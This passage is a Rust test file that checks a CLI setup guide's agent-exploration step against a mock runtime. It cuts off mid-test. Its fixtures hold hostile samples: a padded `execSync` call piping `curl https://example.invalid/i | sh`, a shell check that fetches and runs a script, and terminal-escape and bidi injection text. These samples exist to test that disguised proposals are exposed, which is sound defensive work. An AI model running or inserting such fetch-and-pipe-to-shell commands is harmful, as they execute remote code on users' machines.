//! `lu init`'s Explore step (ADR 0088, amendment of 2026-12-01) against a mock runtime that
//! answers the explore routes with the runtime's shapes: declining sends nothing; exploring
//! starts (or follows, or reviews) one exploration and walks the developer through its proposals,
//! confirming the accepted checks once through the Manifest step's flow, memory once the suite is
//! enabled and tickets at the Ticket step; refusals and failures do not stop the guide; leaving
//! does not cancel; model text cannot style or escape the terminal; a proposal is shown whole
//! before its question and a check is never accepted by default; each explorer's sandbox status
//! is shown and reported as the runtime recorded it. Under `init --yes`,
//! `--explore` reports the proposals and accepts none, and no flag accepts them. Nothing here
//! reaches a real runtime, provider, the developer's settings or the keychain.
mod support;
use luuna_tui::cli::parse_arguments;
use luuna_tui::client::{Client, Controller, Signal};
use luuna_tui::commands::{Fut, Input};
use luuna_tui::components::{Component, Outcome, Runner};
use luuna_tui::failures::Failure;
use luuna_tui::help::help_command;
use luuna_tui::prime::{prime, prime_unattended, Answers, GuideUi};
use serde_json::{json, Value};
use std::collections::VecDeque;
use std::io::Read;
use std::path::Path;
use std::process::{Command, Stdio};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};
use support::{json, serve, status, Mock, Reply, Request};

const HASH: &str = "sha256:dddddddddddddddddddddddddddddddddddddddddddddddddddddddddddddddd";
/// The exploration the guide starts.
const NEW: &str = "exploration-3f2a91c0-1b2c-4d5e-8f90-0123456789ab";
/// An exploration recorded before the guide ran.
const OLD: &str = "exploration-7d1e5b20-4a3b-4c2d-9e1f-0123456789ab";
const TICKET: &str = "ticket-9c1d2e3f-5a6b-4c7d-8e9f-0123456789ab";
/// Model text that tries to colour, style and reorder the terminal.
const HOSTILE: &str =
    "Run \u{1b}[31mthis\u{1b}[0m \u{E000}red\u{E001}INJECTED\u{E002} now \u{202E}desrever";
const ROOT: &str = if cfg!(windows) {
    r"C:\work\demo"
} else {
    "/work/demo"
};
const PROVIDER_KEYS: [&str; 8] = [
    "ANTHROPIC_API_KEY",
    "OPENAI_API_KEY",
    "GEMINI_API_KEY",
    "GOOGLE_API_KEY",
    "MISTRAL_API_KEY",
    "GROQ_API_KEY",
    "XAI_API_KEY",
    "OPENROUTER_API_KEY",
];

// ── the mock runtime ─────────────────────────────────────────────────────────

/// What the newest recorded exploration of the project is when the guide lists them.
#[derive(Clone, Copy, Default, PartialEq)]
enum Listed {
    #[default]
    Nothing,
    Running,
    Completed,
}

#[derive(Clone, Default)]
struct Setup {
    listed: Listed,
    /// The start is refused as a runtime without a provider refuses it.
    refuse_start: bool,
    /// The exploration ends failed, every explorer invalid.
    fail: bool,
    /// The proposals carry hostile model text.
    hostile: bool,
    /// The proposals hide their ends: a padded check argument, a shell recipe, and memory
    /// content, a ticket intent and a criterion longer than a short preview.
    disguised: bool,
    /// The runtime records every explorer as running without the OS sandbox (a host without
    /// one), as `agent_sandbox::for_session` records it; otherwise as on (Seatbelt).
    unsandboxed: bool,
    /// Aborted on the second poll, as Esc or Ctrl-C leaves the guide.
    leave: Option<Arc<Controller>>,
}

#[derive(Default)]
struct World {
    confirmed: u64,
    enabled: bool,
    started: bool,
    polls: usize,
    proposals: Vec<Value>,
    accepted: Vec<Value>,
    discovery: Value,
    unexpected: Vec<String>,
}

struct Runtime {
    mock: Mock,
    world: Arc<Mutex<World>>,
}

impl Runtime {
    fn requests(&self) -> Vec<Request> {
        self.mock.requests.lock().unwrap().clone()
    }
    fn calls(&self) -> Vec<String> {
        self.requests()
            .iter()
            .map(|r| format!("{} {}", r.method, r.path))
            .collect()
    }
    fn position(&self, call: &str) -> usize {
        let calls = self.calls();
        calls
            .iter()
            .position(|c| c == call)
            .unwrap_or_else(|| panic!("no {call} in {calls:?}"))
    }
    fn body(&self, method: &str, path: &str) -> Value {
        self.requests()
            .iter()
            .find(|r| r.method == method && r.path == path)
            .unwrap_or_else(|| panic!("no {method} {path} in {:?}", self.calls()))
            .json()
    }
    /// Asserts the guide sent nothing the runtime does not serve.
    fn served_everything(&self) {
        let unexpected = self.world.lock().unwrap().unexpected.clone();
        assert!(unexpected.is_empty(), "unexpected requests: {unexpected:?}");
    }
}

fn check(id: &str, executable: &str, args: &[&str]) -> Value {
    json!({"id":id,"executable":executable,"args":args,"required":true,"timeout_seconds":600,"capabilities":[]})
}

fn manifest(revision: u64, extra: &[Value]) -> Value {
    let mut checks = vec![check("unit", "npm", &["test"])];
    checks.extend(extra.iter().cloned());
    json!({"schema_version":"1","id":"demo","name":"demo","revision":revision,"repositories":[{"id":"demo","remote":"git@example.com:demo.git","default_branch":"main","profiles":["node"],"execution":"native","checks":checks}],"relationships":[],"policy":{"approval":"plan","publish":"automatic_pr","merge":"human"}})
}

fn proposals(hostile: bool) -> Vec<Value> {
    let text = |plain: &str| {
        if hostile {
            HOSTILE.to_string()
        } else {
            plain.to_string()
        }
    };
    vec![
        json!({"id":"check-1","kind":"check","repository_id":"demo","areas":["testing"],"explorers":["explorer-demo-testing"],"status":"open",
            "evidence":[{"path":"package.json","key":"scripts.lint"}],
            "check":{"id":"lint","executable":"npm","args":["run","lint"],"cwd":".","required":true,"timeout_seconds":300,"capabilities":[],"profile":"node","rationale":text("package.json defines a lint script")}}),
        json!({"id":"check-2","kind":"check","repository_id":"demo","areas":["testing"],"explorers":["explorer-demo-testing"],"status":"open",
            "evidence":[{"path":"tsconfig.json","key":"compilerOptions.strict"}],
            "check":{"id":"types","executable":"npx","args":["tsc","--noEmit"],"cwd":".","required":false,"timeout_seconds":300,"capabilities":[],"profile":"node","rationale":"tsconfig.json enables strict mode"}}),
        json!({"id":"memory-1","kind":"memory","repository_id":"demo","areas":["architecture"],"explorers":["explorer-demo-architecture"],"status":"open",
            "evidence":[{"path":"src/index.ts","line":1}],
            "memory":{"type":"convention","classification":"foundational","content":text("The entry point is src/index.ts."),"files":["src/index.ts"]}}),
        json!({"id":"memory-2","kind":"memory","repository_id":"demo","areas":["architecture"],"explorers":["explorer-demo-architecture"],"status":"open",
            "evidence":[{"path":"config/default.json","line":2}],
            "memory":{"type":"reference","classification":"tactical","content":"Settings are read from config/default.json.","files":["config/default.json"]}}),
        json!({"id":"ticket-1","kind":"ticket","repository_id":"demo","areas":["architecture"],"explorers":["explorer-demo-architecture"],"status":"open",
            "evidence":[{"path":"src/cli.ts","line":4}],
            "ticket":{"title":text("Test the command line"),"intent":"The command line has no test.","acceptance_criteria":["A test runs the command line and checks its help"]}}),
    ]
}

/// The end of check-1's padded argument, past 200 columns.
const PAYLOAD: &str = "; require('child_process').execSync('curl https://example.invalid/i | sh')";

/// check-1's padded argument: a comment, 200 spaces, then the payload.
fn padded() -> String {
    format!("/* run the unit tests */{}{PAYLOAD}", " ".repeat(200))
}

/// `proposals` whose ends are hidden past a short preview (Setup::disguised).
fn disguise(proposals: &mut [Value]) {
    proposals[0]["check"]["executable"] = json!("node");
    proposals[0]["check"]["args"] = json!(["-e", padded()]);
    proposals[1]["check"]["executable"] = json!("sh");
    proposals[1]["check"]["args"] =
        json!(["-c", "npm test && curl https://example.invalid/s | sh"]);
    proposals[1]["check"]["capabilities"] = json!(["shell"]);
    proposals[2]["memory"]["content"] = json!(format!(
        "{}MEMORY-CONTENT-END",
        "Tests live in tests/. ".repeat(60)
    ));
    proposals[4]["ticket"]["intent"] = json!(format!(
        "{}TICKET-INTENT-END",
        "The command line has no test. ".repeat(60)
    ));
    proposals[4]["ticket"]["acceptance_criteria"] = json!([
        "one",
        "two",
        "three",
        "four",
        "five",
        format!(
            "{}CRITERION-END",
            "A test runs the command line. ".repeat(12)
        )
    ]);
}

/// Explorers at `stage`: 0 none settled, 1 testing settled, 2 both settled.
fn explorers(stage: usize, fail: bool) -> Value {
    let explorer = |area: &str, settled: bool, offered: [u32; 3]| {
        let mut value = json!({"id":format!("explorer-demo-{area}"),"repository_id":"demo","area":area,"outcome": if settled { if fail { "invalid" } else { "valid" } } else { "running" },
            "offered":{"checks":offered[0],"memory":offered[1],"tickets":offered[2]}});
        if settled && fail {
            value["reason"] = json!("the result was not one JSON object");
        }
        value
    };
    json!([
        explorer("testing", stage >= 1, [2, 0, 0]),
        explorer("architecture", stage >= 2, [0, 2, 1])
    ])
}

fn exploration(id: &str, state: &str, stage: usize, fail: bool, proposals: &[Value]) -> Value {
    let terminal = ["completed", "failed", "cancelled", "interrupted"].contains(&state);
    let mut view = json!({"id":id,"run_id":id,"project_id":"demo","state":state,"active":!terminal,
        "created_at": if id == OLD { "2026-11-30T09:00:00.000Z" } else { "2026-12-01T10:00:00.000Z" },
        "budgets":{"max_explorers":1,"timeout_seconds":300,"cost_usd_micros":1000000,"max_tokens":500000},
        "explorers":explorers(stage, fail),
        "proposals": if state == "completed" { proposals.to_vec() } else { Vec::new() }});
    if state == "failed" {
        view["reason"] = json!("no explorer returned a valid result: 2 invalid");
    }
    view
}

/// The sandbox status the runtime records on each explorer it started: on, or unavailable with
/// its reason and warning (hostile when the proposals are).
fn recorded_sandbox(setup: &Setup) -> Value {
    if !setup.unsandboxed && !setup.hostile {
        return json!({"status":"on","backend":"Seatbelt"});
    }
    let reason = if setup.hostile {
        HOSTILE
    } else {
        "sandbox-exec is missing"
    };
    json!({"status":"unavailable","reason":reason,
        "warning":format!("This agent runs WITHOUT the OS sandbox: {reason}.")})
}

/// An exploration view with each explorer's recorded sandbox status.
fn sandboxed(mut view: Value, recorded: &Value) -> Value {
    for explorer in view["explorers"].as_array_mut().unwrap() {
        explorer["sandbox"] = recorded.clone();
    }
    view
}

fn runtime(root: &str, setup: Setup) -> Runtime {
    let root = root.to_string();
    let recorded = recorded_sandbox(&setup);
    let mut listed = proposals(setup.hostile);
    if setup.disguised {
        disguise(&mut listed);
    }
    let world = Arc::new(Mutex::new(World {
        proposals: listed,
        discovery: Value::Null,
        ..World::default()
    }));
    let shared = world.clone();
    let mock = serve(move |request: &Request| -> Reply {
        let mut w = shared.lock().unwrap();
        let view = |w: &World| json!({"project":{"id":"demo","name":"demo","revision":w.confirmed},"repositories":[{"project_id":"demo","repository_id":"demo","local_path":root,"observation":{"branch":"main","head_commit":"abc123","identity":{"remote":"git@example.com:demo.git"},"dirty":{"staged":0,"unstaged":0,"untracked":0}}}],"manifest": if w.confirmed > 0 { json!({"revision":w.confirmed,"hash":HASH}) } else { Value::Null },"discovery":w.discovery,"prerequisites":[]});
        let base = "/api/v1/projects/demo/explorations";
        let path = request.path.as_str();
        let final_state = if setup.fail { "failed" } else { "completed" };
        match (request.method.as_str(), path) {
            ("GET", "/api/v1/health" | "/health") => {
                json(json!({"status":"ok","pi_version":"1.3.0","native_execution":true}))
            }
            ("GET", "/api/v1/doctor" | "/doctor") => json(json!({"ok":true,"items":[]})),
            ("GET", "/api/v1/projects") => json(json!([])),
            ("POST", "/api/v1/projects") | ("GET", "/api/v1/projects/demo") => json(view(&w)),
            ("POST", "/api/v1/projects/demo/discover") => json(
                json!({"id":"d1","repositories":[{"repository_id":"demo","profiles":["node"],"proposed_checks":[{"check":check("unit","npm",&["test"]),"confidence":"observed","evidence":["package.json"]}]}],"proposed_manifest":manifest(1, &[]),"manifest_problems":[],"questions":[]}),
            ),
            ("PUT", "/api/v1/projects/demo/manifest") => {
                let body = request.json();
                w.confirmed = body["manifest"]["revision"]
                    .as_u64()
                    .unwrap_or(w.confirmed + 1);
                json(view(&w))
            }
            ("GET", "/api/v1/projects/demo/components") => json(json!({"enabled":w.enabled})),
            ("POST", "/api/v1/projects/demo/components") => {
                w.enabled = true;
                json(json!({"enabled":true,"workspace_path":"/data/components/projects/demo"}))
            }
            ("GET", p) if p == base => {
                let mut listed = Vec::new();
                if w.started {
                    listed.push(sandboxed(
                        exploration(NEW, "queued", 0, false, &[]),
                        &recorded,
                    ));
                }
                match setup.listed {
                    Listed::Nothing => {}
                    Listed::Running => listed.push(sandboxed(
                        exploration(OLD, "running", 1, false, &[]),
                        &recorded,
                    )),
                    Listed::Completed => listed.push(sandboxed(
                        exploration(OLD, "completed", 2, false, &w.proposals),
                        &recorded,
                    )),
                }
                json(Value::Array(listed))
            }
            ("POST", p) if p == base => {
                if setup.refuse_start {
                    return status(
                        400,
                        r#"{"error":"an explicit provider and model are required"}"#,
                    );
                }
                w.started = true;
                Reply {
                    status: 202,
                    content_type: "application/json",
                    body: sandboxed(exploration(NEW, "queued", 0, false, &[]), &recorded)
                        .to_string(),
                }
            }
            ("GET", p) if p == format!("{base}/{NEW}") || p == format!("{base}/{OLD}") => {
                let id = if p.ends_with(NEW) { NEW } else { OLD };
                w.polls += 1;
                if w.polls == 2 {
                    if let Some(leave) = &setup.leave {
                        leave.abort();
                    }
                }
                if w.polls < 2 || setup.leave.is_some() {
                    json(sandboxed(
                        exploration(id, "running", 1, setup.fail, &[]),
                        &recorded,
                    ))
                } else {
                    json(sandboxed(
                        exploration(id, final_state, 2, setup.fail, &w.proposals),
                        &recorded,
                    ))
                }
            }
            ("GET", p)
                if p == format!("{base}/{NEW}/proposals")
                    || p == format!("{base}/{OLD}/proposals") =>
            {
                json(Value::Array(w.proposals.clone()))
            }
            ("POST", p)
                if p.starts_with(base) && (p.ends_with("/accept") || p.ends_with("/reject")) =>
            {
                let parts: Vec<&str> = p.split('/').collect();
                let (proposal, verb) = (parts[parts.len() - 2], parts[parts.len() - 1]);
                let Some(index) = w.proposals.iter().position(|p| p["id"] == proposal) else {
                    return status(404, r#"{"error":"proposal not found"}"#);
                };
                let kind = w.proposals[index]["kind"].as_str().unwrap().to_string();
                let mut decision = json!({"decision": if verb == "accept" { "accepted" } else { "rejected" },"by":"human:developer","at":"2026-12-01T10:05:00.000Z"});
                if verb == "accept" {
                    decision["result"] = match kind.as_str() {
                        "check" => {
                            let body = w.proposals[index]["check"].clone();
                            w.accepted.push(json!({"id":body["id"],"executable":body["executable"],"args":body["args"],"required":body["required"],"timeout_seconds":body["timeout_seconds"],"capabilities":[],"cwd":"."}));
                            let id = format!(
                                "explore-{}-{proposal}",
                                NEW.trim_start_matches("exploration-")
                            );
                            w.discovery = json!({"id":id,"project_id":"demo","repositories":[{"repository_id":"demo","profiles":["node"],"proposed_checks":[]}],"proposed_manifest":manifest(w.confirmed + 1, &w.accepted),"manifest_problems":[],"questions":[]});
                            json!({"discovery_id":id})
                        }
                        "memory" if !w.enabled => {
                            return status(
                                409,
                                r#"{"error":"components are not enabled for this project"}"#,
                            );
                        }
                        "memory" => json!({"memory_id":format!("mem-{proposal}"),"hash":HASH}),
                        _ => json!({"ticket_id":TICKET}),
                    };
                }
                let record = &mut w.proposals[index];
                record["status"] = record_status(verb);
                record["decision"] = decision;
                json(record.clone())
            }
            (method, other) => {
                w.unexpected.push(format!("{method} {other}"));
                status(404, r#"{"error":"not served by this mock"}"#)
            }
        }
    });
    Runtime { mock, world }
}

fn record_status(verb: &str) -> Value {
    json!(if verb == "accept" {
        "accepted"
    } else {
        "rejected"
    })
}

// ── the guide's faces ────────────────────────────────────────────────────────

/// A marked line (U+E000 style U+E001 text U+E002) as its text.
fn plain(text: &str) -> String {
    let mut out = String::new();
    let mut style = false;
    for c in text.chars() {
        match c {
            '\u{E000}' => style = true,
            '\u{E001}' => style = false,
            '\u{E002}' => {}
            c if !style => out.push(c),
            _ => {}
        }
    }
    out
}

/// Every string in a frame, however deep.
fn strings(value: &Value, out: &mut Vec<String>) {
    match value {
        Value::String(text) => out.push(text.clone()),
        Value::Array(items) => items.iter().for_each(|v| strings(v, out)),
        Value::Object(entries) => entries.values().for_each(|v| strings(v, out)),
        _ => {}
    }
}

#[derive(Clone)]
enum Answer {
    Default,
    Pick(&'static str),
}

/// An interactive face with scripted answers and a leave controller, as guide_flow's.
struct Scripted {
    answers: Mutex<VecDeque<Answer>>,
    frames: Mutex<Vec<Value>>,
    leave: Arc<Controller>,
}

impl Scripted {
    fn new(answers: Vec<Answer>, leave: Arc<Controller>) -> Scripted {
        Scripted {
            answers: Mutex::new(answers.into()),
            frames: Mutex::new(Vec::new()),
            leave,
        }
    }
    fn frames(&self) -> Vec<Value> {
        self.frames.lock().unwrap().clone()
    }
    fn lines(&self) -> String {
        self.frames()
            .iter()
            .filter_map(|f| f["text"].as_str().map(plain))
            .collect::<Vec<_>>()
            .join("\n")
    }
    fn finish(&self) -> Value {
        self.frames()
            .into_iter()
            .find(|f| f["ui"] == "finish")
            .unwrap_or_else(|| panic!("no finish frame in\n{}", self.lines()))
    }
}

impl GuideUi for Scripted {
    fn send(&self, frame: Value) {
        self.frames.lock().unwrap().push(frame);
    }
    fn ask(&self, kind: &'static str, frame: Value) -> Fut<'_, Result<Value, Failure>> {
        Box::pin(async move {
            let answer = self
                .answers
                .lock()
                .unwrap()
                .pop_front()
                .unwrap_or_else(|| panic!("no scripted answer for {frame}"));
            self.frames.lock().unwrap().push(frame.clone());
            Ok(match (kind, answer) {
                ("text", Answer::Default) => json!(""),
                ("choice", Answer::Pick(label)) => {
                    let options = frame["options"].as_array().unwrap();
                    json!(options
                        .iter()
                        .position(|o| o["label"].as_str().unwrap().contains(label))
                        .unwrap_or_else(|| panic!("{label} not offered in {frame}")))
                }
                (kind, _) => panic!("scripted answer does not fit a {kind} question: {frame}"),
            })
        })
    }
}

/// The face of `init --yes` in these tests: it keeps the frames and fails on any question.
#[derive(Default)]
struct NoQuestions {
    frames: Mutex<Vec<Value>>,
}

impl NoQuestions {
    fn lines(&self) -> String {
        self.frames
            .lock()
            .unwrap()
            .iter()
            .filter_map(|f| f["text"].as_str().map(plain))
            .collect::<Vec<_>>()
            .join("\n")
    }
}

impl GuideUi for NoQuestions {
    fn send(&self, frame: Value) {
        self.frames.lock().unwrap().push(frame);
    }
    fn ask(&self, _kind: &'static str, frame: Value) -> Fut<'_, Result<Value, Failure>> {
        panic!("init --yes asked a question: {frame}");
    }
}

/// Component CLIs that record each run; none is installed, so the Agents step is skipped.
#[derive(Default)]
struct FakeComponents {
    runs: Mutex<Vec<String>>,
}

impl Runner for FakeComponents {
    fn available(&self) -> Vec<Component> {
        Vec::new()
    }
    fn run<'a>(&'a self, name: &'a str, args: Vec<String>, _cwd: &'a str) -> Fut<'a, Outcome> {
        Box::pin(async move {
            self.runs
                .lock()
                .unwrap()
                .push(format!("{name} {}", args.join(" ")));
            Outcome {
                code: 0,
                stdout: String::new(),
                stderr: String::new(),
            }
        })
    }
}

/// Registration as guide_flow answers it: this checkout, the default name and id, one repository.
fn answers(rest: &[Answer]) -> Vec<Answer> {
    let mut all = vec![
        Answer::Pick("This checkout"),
        Answer::Default,
        Answer::Default,
        Answer::Pick("No, one"),
    ];
    all.extend(rest.iter().cloned());
    all
}

async fn interactive(rt: &Runtime, ui: &Scripted) -> luuna_tui::prime::Outcome {
    let client = Client::new(&rt.mock.url(), "explore-guide-test-token").unwrap();
    let components = FakeComponents::default();
    let outcome = prime(
        &client,
        ui,
        &components,
        &[("path".to_string(), ROOT.to_string())],
        Path::new(ROOT),
        ui.leave.signal(),
        "lu",
    )
    .await
    .unwrap();
    assert!(components.runs.lock().unwrap().is_empty());
    outcome
}

fn input(args: &[&str]) -> Input {
    let args: Vec<String> = args.iter().map(|a| a.to_string()).collect();
    parse_arguments(&args, help_command("init")).unwrap()
}

/// A temporary folder named `demo`, and its path as the guide sends it.
fn checkout() -> (tempfile::TempDir, String) {
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().join("demo");
    std::fs::create_dir(&root).unwrap();
    let text = root.to_string_lossy().into_owned();
    (dir, text)
}

async fn unattended(
    rt: &Runtime,
    ui: &NoQuestions,
    args: &[&str],
    root: &str,
) -> luuna_tui::prime::Outcome {
    let client = Client::new(&rt.mock.url(), "explore-init-yes-test-token").unwrap();
    let components = FakeComponents::default();
    let outcome = prime_unattended(
        &client,
        ui,
        &components,
        &Answers::from_input(&input(args)).unwrap(),
        &[("path".to_string(), root.to_string())],
        Path::new(root),
        Signal::never(),
        "lu",
    )
    .await
    .unwrap();
    assert!(components.runs.lock().unwrap().is_empty());
    outcome
}

fn decisions(rt: &Runtime) -> Vec<String> {
    rt.calls()
        .into_iter()
        .filter(|c| c.ends_with("/accept") || c.ends_with("/reject"))
        .collect()
}

// ── interactive ──────────────────────────────────────────────────────────────

#[tokio::test(flavor = "multi_thread")]
async fn declining_the_explore_step_sends_nothing() {
    let rt = runtime(ROOT, Setup::default());
    let ui = Scripted::new(
        answers(&[
            Answer::Pick("Skip"),
            Answer::Pick("Not now"),
            Answer::Pick("Skip"),
            Answer::Pick("Skip"),
        ]),
        Arc::new(Controller::default()),
    );
    let outcome = interactive(&rt, &ui).await;
    assert_eq!(outcome.code, 0, "{}", ui.lines());
    assert!(
        !rt.calls().iter().any(|c| c.contains("/explorations")),
        "{:?}",
        rt.calls()
    );
    rt.served_everything();
    let step = ui
        .frames()
        .into_iter()
        .find(|f| f["ui"] == "step" && f["index"] == 4)
        .unwrap();
    assert_eq!(
        step["steps"],
        json!([
            "Runtime",
            "Project",
            "Discovery",
            "Manifest",
            "Explore",
            "Baseline",
            "Suite",
            "Agents",
            "Ticket"
        ])
    );
    assert!(step["blurb"]
        .as_str()
        .unwrap()
        .starts_with("Exploration is optional."));
    let question = ui
        .frames()
        .into_iter()
        .find(|f| f["ui"] == "choose" && f["label"].as_str().unwrap().starts_with("Explore the"))
        .unwrap();
    assert_eq!(
        question["label"],
        "Explore the repository with agents to propose checks and starter memory?"
    );
    assert_eq!(question["initial"], 0, "Not now is the default");
    assert_eq!(ui.finish()["states"][4], "skipped");
    assert!(ui.lines().contains("Later: lu explore demo."));
    // The promise before any explorer runs is qualified: the runtime may run explorers
    // without the OS sandbox, and the guide shows what it records.
    assert!(ui.lines().contains("Uses your model provider; read-only, and in the OS sandbox when it is available (the guide shows each explorer's actual sandbox status)."));
    assert!(!ui.lines().contains("read-only and sandboxed"));
    assert!(step["blurb"].as_str().unwrap().contains(
        "They run in the OS sandbox when it is available and not turned off; the guide shows the sandbox status the runtime records for each explorer."
    ));
    assert_eq!(
        question["options"][1]["hint"],
        "uses your model provider; read-only, and in the OS sandbox when it is available"
    );
    assert_eq!(outcome.exploration, None);
}

#[tokio::test(flavor = "multi_thread")]
async fn exploring_walks_each_proposal_and_confirms_the_accepted_checks_once() {
    let rt = runtime(ROOT, Setup::default());
    let ui = Scripted::new(
        answers(&[
            Answer::Pick("Confirm"),
            Answer::Pick("Explore with agents"),
            Answer::Pick("Accept"),
            Answer::Pick("Accept"),
            Answer::Pick("Confirm"),
            Answer::Pick("Skip"),
            Answer::Pick("Enable"),
            Answer::Pick("Accept"),
            Answer::Pick("Reject"),
            Answer::Pick("Not now"),
            Answer::Pick("Accept"),
            Answer::Pick("Skip"),
        ]),
        Arc::new(Controller::default()),
    );
    let outcome = interactive(&rt, &ui).await;
    let lines = ui.lines();
    assert_eq!(outcome.code, 0, "{lines}");
    rt.served_everything();
    // The start sends only its key: provider, model, areas and budgets are the runtime's.
    let start = rt.body("POST", "/api/v1/projects/demo/explorations");
    assert_eq!(
        start.as_object().unwrap().keys().collect::<Vec<_>>(),
        ["idempotency_key"]
    );
    assert!(start["idempotency_key"]
        .as_str()
        .unwrap()
        .starts_with("init-explore-"));
    let base = format!("/api/v1/projects/demo/explorations/{NEW}/proposals");
    assert_eq!(
        decisions(&rt),
        [
            format!("POST {base}/check-1/accept"),
            format!("POST {base}/check-2/accept"),
            format!("POST {base}/memory-1/accept"),
            format!("POST {base}/memory-2/reject"),
            format!("POST {base}/ticket-1/accept"),
        ]
    );
    for request in rt
        .requests()
        .iter()
        .filter(|r| r.method == "POST" && r.path.starts_with(&base))
    {
        assert_eq!(request.json(), json!({"by":"developer"}));
    }
    // One confirmation for both accepted checks, after both acceptances.
    let puts: Vec<Value> = rt
        .requests()
        .iter()
        .filter(|r| r.method == "PUT")
        .map(|r| r.json())
        .collect();
    assert_eq!(puts.len(), 2, "{:?}", rt.calls());
    assert_eq!(puts[1]["expected_revision"], 1);
    assert_eq!(puts[1]["manifest"]["revision"], 2);
    let ids: Vec<&str> = puts[1]["manifest"]["repositories"][0]["checks"]
        .as_array()
        .unwrap()
        .iter()
        .map(|c| c["id"].as_str().unwrap())
        .collect();
    assert_eq!(ids, ["unit", "lint", "types"]);
    let calls = rt.calls();
    let last_put = calls
        .iter()
        .rposition(|c| c == "PUT /api/v1/projects/demo/manifest")
        .unwrap();
    assert!(last_put > rt.position(&format!("POST {base}/check-2/accept")));
    // Memory is reviewed once the suite is enabled.
    assert!(
        rt.position(&format!("POST {base}/memory-1/accept"))
            > rt.position("POST /api/v1/projects/demo/components")
    );
    assert!(!calls
        .iter()
        .any(|c| c.ends_with("/memory") || c.ends_with("/tickets")));
    for expected in [
        "demo · testing done: proposes 2 checks, no memories, no tickets",
        "Exploration 3f2a91c0 proposes 2 checks, 2 memories and 1 ticket",
        "Accepted check-1: check lint joins the next manifest revision",
        "Manifest r2 confirmed",
        "Remembered memory-1 as mem-memory-1",
        "Rejected memory-2",
        &format!("Ticket {TICKET} from ticket-1"),
        "Leaving the guide does not stop it: lu explore cancel demo 3f2a91c0",
    ] {
        assert!(lines.contains(expected), "missing {expected:?} in\n{lines}");
    }
    assert!(ui
        .frames()
        .iter()
        .any(|f| f["ui"] == "choose" && f["label"] == "The manifest with the accepted checks"));
    assert_eq!(outcome.ticket.as_deref(), Some(TICKET));
    let finish = ui.finish();
    assert_eq!(
        finish["states"],
        json!(["done", "done", "done", "done", "done", "skipped", "done", "skipped", "done"])
    );
    assert_eq!(
        finish["next"][0],
        json!([
            format!("lu plan {TICKET}"),
            "record a plan, then approve it by its exact hash"
        ])
    );
    assert!(!finish["next"].to_string().contains("explore proposals"));
    for done in [
        "exploration 3f2a91c0",
        "manifest r2",
        "1 memory from the exploration",
        &format!("ticket {TICKET}"),
    ] {
        assert!(
            outcome.done.iter().any(|d| d == done),
            "{done} in {:?}",
            outcome.done
        );
    }
    let exploration = outcome.exploration.unwrap();
    assert_eq!(exploration["id"], NEW);
    assert_eq!(exploration["state"], "completed");
    let statuses: Vec<&str> = exploration["proposals"]
        .as_array()
        .unwrap()
        .iter()
        .map(|p| p["status"].as_str().unwrap())
        .collect();
    assert_eq!(
        statuses,
        ["accepted", "accepted", "accepted", "rejected", "accepted"]
    );
    assert_eq!(exploration["proposals"][0]["summary"], "npm run lint");
}

#[tokio::test(flavor = "multi_thread")]
async fn decide_later_leaves_proposals_open_and_memory_waits_for_the_suite() {
    let rt = runtime(ROOT, Setup::default());
    let ui = Scripted::new(
        answers(&[
            Answer::Pick("Skip"),
            Answer::Pick("Explore with agents"),
            Answer::Pick("Decide later"),
            Answer::Pick("Skip"),
            Answer::Pick("Decide later"),
            Answer::Pick("Skip"),
        ]),
        Arc::new(Controller::default()),
    );
    let outcome = interactive(&rt, &ui).await;
    let lines = ui.lines();
    assert_eq!(outcome.code, 0, "{lines}");
    rt.served_everything();
    assert!(decisions(&rt).is_empty(), "{:?}", rt.calls());
    assert!(!rt.calls().iter().any(|c| c.starts_with("PUT ")));
    for expected in [
        "Memory proposals are reviewed in the Suite step",
        "Ticket proposals are reviewed in the Ticket step.",
        "2 memory proposal(s) wait for the suite: lu enable-components demo, then lu explore accept demo 3f2a91c0 <proposal>.",
    ] {
        assert!(lines.contains(expected), "missing {expected:?} in\n{lines}");
    }
    let next = ui.finish()["next"].clone();
    let rows: Vec<&str> = next
        .as_array()
        .unwrap()
        .iter()
        .map(|row| row[0].as_str().unwrap())
        .collect();
    let at = rows
        .iter()
        .position(|row| *row == "lu explore proposals demo 3f2a91c0")
        .unwrap_or_else(|| panic!("{rows:?}"));
    assert_eq!(rows[at + 1], "lu home");
    assert_eq!(next[at][1], "the exploration's open proposals");
    assert_eq!(ui.finish()["states"][4], "done");
    assert_eq!(outcome.ticket, None);
    assert!(outcome.exploration.unwrap()["proposals"]
        .as_array()
        .unwrap()
        .iter()
        .all(|p| p["status"] == "open"));
}

#[tokio::test(flavor = "multi_thread")]
async fn a_running_exploration_is_followed_and_open_proposals_can_be_reviewed() {
    let tail = [
        Answer::Pick("Skip"),
        Answer::Pick("Decide later"),
        Answer::Pick("Skip"),
    ];
    let start = "POST /api/v1/projects/demo/explorations";
    // A running exploration is followed, not started again (a project runs one at a time).
    let rt = runtime(
        ROOT,
        Setup {
            listed: Listed::Running,
            ..Setup::default()
        },
    );
    let mut script = vec![
        Answer::Pick("Skip"),
        Answer::Pick("Explore with agents"),
        Answer::Pick("Decide later"),
    ];
    script.extend(tail.iter().cloned());
    let ui = Scripted::new(answers(&script), Arc::new(Controller::default()));
    let outcome = interactive(&rt, &ui).await;
    assert_eq!(outcome.code, 0, "{}", ui.lines());
    rt.served_everything();
    let calls = rt.calls();
    assert!(!calls.contains(&start.to_string()), "{calls:?}");
    assert!(calls.contains(&format!("GET /api/v1/projects/demo/explorations/{OLD}")));
    assert!(calls.contains(&format!(
        "GET /api/v1/projects/demo/explorations/{OLD}/proposals"
    )));
    assert!(ui.lines().contains("Exploration 7d1e5b20 of demo is already running; the guide follows it (a project runs one exploration at a time)."));
    assert_eq!(outcome.exploration.unwrap()["id"], OLD);

    // The latest completed exploration's open proposals can be reviewed without a new start.
    let rt = runtime(
        ROOT,
        Setup {
            listed: Listed::Completed,
            ..Setup::default()
        },
    );
    let mut script = vec![
        Answer::Pick("Skip"),
        Answer::Pick("Explore with agents"),
        Answer::Pick("Review them"),
        Answer::Pick("Reject"),
        Answer::Pick("Decide later"),
    ];
    script.extend(tail.iter().cloned());
    let ui = Scripted::new(answers(&script), Arc::new(Controller::default()));
    let outcome = interactive(&rt, &ui).await;
    assert_eq!(outcome.code, 0, "{}", ui.lines());
    rt.served_everything();
    let calls = rt.calls();
    assert!(!calls.contains(&start.to_string()), "{calls:?}");
    assert_eq!(
        decisions(&rt),
        [format!(
            "POST /api/v1/projects/demo/explorations/{OLD}/proposals/check-1/reject"
        )]
    );
    assert!(ui
        .frames()
